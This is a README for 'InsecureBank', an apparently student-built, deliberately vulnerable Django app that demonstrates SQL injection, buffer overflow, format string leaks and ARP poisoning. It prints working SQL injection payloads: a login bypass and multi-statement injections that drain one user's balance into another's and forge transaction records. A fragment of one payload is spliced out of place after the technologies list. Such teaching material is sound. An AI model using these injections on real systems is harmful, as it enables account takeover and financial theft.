# Cybersecurity Demonstration Suite - InsecureBank

An educational platform demonstrating common cybersecurity vulnerabilities and attacks. Originally built as a final project for CS4001 Offensive Security course.

## Features

### 🔴 SQL Injection Demonstrations
- **Vulnerable Login**: Traditional SQL injection vulnerability with raw query execution
- **Secure Login**: Demonstrates proper parameterized queries and secure authentication
- **Banking System**: Original SQL injection vulnerable banking application

### 💥 Memory Corruption Attacks
- **Buffer Overflow Demo**: Simulates buffer overflow with stack corruption visualization
- **Format String Attack Demo**: Shows memory leakage through format string vulnerabilities

### 🌐 Network Attacks
- **ARP Poisoning Simulation**: Educational demonstration of man-in-the-middle attacks

## Educational Purpose

Each demonstration includes:
- Clear explanation of the vulnerability
- Why the attack is dangerous
- How attackers exploit it
- Prevention techniques and best practices
- OWASP educational notes

## What I Learned

### SQL Injection
* Form inputs are vulnerable when unsanitized data executes raw SQL queries
* Single vs. multi-statement injection depends on backend SQL execution
* Django's ORM prevents injection, but raw SQL requires careful handling

### Memory Attacks
* Buffer overflows can overwrite critical memory areas like return addresses
* Format string vulnerabilities leak sensitive memory contents
* Modern protections: ASLR, DEP, stack canaries

### Network Attacks
* ARP poisoning enables man-in-the-middle positions
* Local network attacks can intercept traffic
* Prevention: Network segmentation, ARP inspection, VPNs

## Running the Application

### Recommended: Using Docker
```bash
docker build -t cybersecurity-demo .
docker run -p 8000:8000 cybersecurity-demo
```

### Alternative: Local Development
```bash
# Install dependencies
pip install django bcrypt

# Run migrations
python manage.py migrate

# Start server
python manage.py runserver
```

Visit: http://localhost:8000/

## Attack Demonstrations

### SQL Injection Examples

**Easy Bypass:**
```
Username: ' or '1'='1
Password: (anything)
```

**Complex Attack (Multi-statement):**
Transfer balance between users 'demo' and 'hackerman':
```
'; UPDATE bank_bankaccount SET balance = balance + (SELECT balance FROM bank_bankaccount WHERE owner_id = (SELECT id FROM auth_user WHERE username='demo')) WHERE owner_id = (SELECT id FROM auth_user WHERE username='hackerman'); UPDATE bank_bankaccount SET balance = 0 WHERE owner_id = (SELECT id FROM auth_user WHERE username='demo'); SELECT * FROM auth_user WHERE username='
```

### Buffer Overflow
Try entering more than 10 characters in the username field to see stack corruption.

### Format String Attack
Use specifiers like `%x %x %s` to leak memory contents.

### ARP Poisoning
Interactive simulation of network traffic interception.

## Security Best Practices Demonstrated

- ✅ Parameterized queries
- ✅ Password hashing (bcrypt/PBKDF2)
- ✅ Input validation
- ✅ Bounds checking
- ✅ Network security monitoring
- ✅ Secure coding patterns

## Disclaimer

⚠️ **Educational Use Only**
This application intentionally contains security vulnerabilities for demonstration purposes. Never deploy these patterns in production systems!

## Technologies Used

- Django Web Framework
- SQLite Database
- Bootstrap 5 UI
- bcrypt for password hashing
  'Deposit',
  '0'
);

INSERT INTO bank_transaction (bank_account_id, amount, note, type, transaction_date)
VALUES (
  (SELECT id FROM bank_bankaccount WHERE owner_id = (SELECT id FROM auth_user WHERE username='demo')),
  -1*(SELECT balance from bank_bankaccount WHERE owner_id = (SELECT id FROM auth_user WHERE username='demo')),
  'Youve been hacked by the infamous Hackerman!',
  'Withdrawal',
  '0'
);

UPDATE bank_bankaccount
SET balance = 0
WHERE owner_id = (SELECT id FROM auth_user WHERE username='demo'); 

SELECT * FROM auth_user WHERE username='fail
```

## Final Notes

This project was built in the span of 24 hours, so there is room left for improvement. While the vulnerability does work, the database design is not the best. The transaction table should not be a table that gets updated manually, but rather automatically when the bankaccount table gets modified. This would greatly simplify the complex example above and make the demo more realistic.

## Added Toolkit Features

- Fixed multithreaded, timeout-safe port scanner in Django demo (`bank/views.py`, `bank/templates/portscan.html`).
- Added standalone CLI toolkit: `crypto_toolkit.py` for port scanning and encryption/decryption (Caesar, Vigenere, Rail Fence, Hill 2x2).
- Added integrated bank security simulator menu: `bank_security_simulator.py`.
- Improved input validation and error handling.
